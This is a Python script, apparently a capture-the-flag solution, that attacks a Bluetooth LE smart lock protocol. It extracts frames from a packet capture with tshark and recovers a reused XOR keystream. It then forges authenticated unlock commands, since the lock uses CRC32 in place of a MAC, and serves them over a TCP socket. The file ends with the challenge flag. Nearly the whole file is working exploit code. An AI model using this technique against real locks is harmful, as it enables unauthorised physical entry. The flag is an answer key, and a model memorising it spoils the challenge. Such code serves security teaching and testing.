import subprocess
from pathlib import Path
import zlib
import socketserver

BASE = Path(__file__).resolve().parent
CAPTURE_FILE = BASE / "capture-3_2.pcap"

HOST = "0.0.0.0"
PORT = 9101

STATUS_OPCODE = bytes([0x00])

def tshark(filters):
    #'bluetooth.src == d0:3e:7d:7a:c8:3d'
    cmd = [
        "tshark", "-2" ,
        "-r", CAPTURE_FILE,
        "-Y", filters,
        "-T", "fields",
        "-e", "btatt.value",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True)
    if result.returncode != 0: 
        raise Exception("tshark execution error.")

    result = [x for x in result.stdout.splitlines() if x]
    return result

def xor(a: bytes, b: bytes):
    return bytes(x ^ y for x, y in zip(a, b))


def crypt(opcode: bytes, counter: bytes, challenge: bytes, pad: bytes):
    # Reconstructed frame: OPCODE | COUNTER | CHALLENGE | CRC32
    plaintext  = opcode + counter + challenge
    plaintext += (zlib.crc32(plaintext) & 0xffffffff).to_bytes(4, "little")
    return xor(plaintext, pad)

def build_frame(opcode: bytes, challenge: bytes):
    global counter_val
    counter = counter_val.to_bytes(2, "little")
    counter_val += 1
    return crypt(opcode, counter, challenge, keystream)

# (counter, challenge, ciphertext)
triples = list(zip(*[iter(tshark(f"bluetooth.src == d0:3e:7d:7a:c8:3d"))] * 3))

keystreams = set()
for init_counter, challenge, ciphertext in triples:
    # Handshake counter + 1
    counter = (int.from_bytes(bytes.fromhex(init_counter), "little") + 1).to_bytes(2, "little")
    keystream = crypt(STATUS_OPCODE, counter, bytes.fromhex(challenge), bytes.fromhex(ciphertext))
    keystreams.add(keystream.hex())

keystream = bytes.fromhex(next(iter(keystreams)))

# Extract the command opcodes by xoring the first byte of the keystream and the command sent by the lock
cmd_values = tshark("btatt.opcode == 0x12 && btatt.handle == 0x0015")
command_opcodes = [xor(bytes.fromhex(c), keystream)[0] for c in cmd_values]
# Unlock command is 0x01, as confirmed by command_opcodes
CMD_OPCODE = bytes([0x01])

counter_val = max(int.from_bytes(bytes.fromhex(c), "little") for c,_,_ in triples) + 2

class MyTCPHandler(socketserver.StreamRequestHandler):
    def handle(self):
        # NOTIFY 0x<challenge handle> <challenge, 8 hex digits>
        line = self.rfile.readline().decode().strip()
        print("Received:", line)
        if not line.startswith("NOTIFY"):
            return
        _, _handle, challenge_hex = line.split()
        challenge = bytes.fromhex(challenge_hex)
        
        # WRITE 0x<command handle> <frame, 22 hex digits>
        frame = build_frame(opcode=CMD_OPCODE, challenge=challenge)
        resp = f"WRITE 0x0015 {frame.hex()}\n"
        print("Sent:", resp.strip())
        self.wfile.write(resp.encode())

        # The lock replies with a status and closes the socket
        status = self.rfile.readline().decode().strip()
        
        if status:
            print("status:", status)
      


if __name__ == "__main__":
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer((HOST, PORT), MyTCPHandler) as server:
        server.serve_forever()

# netsec{cr32_1s_n0t_4_m4c_db45d370}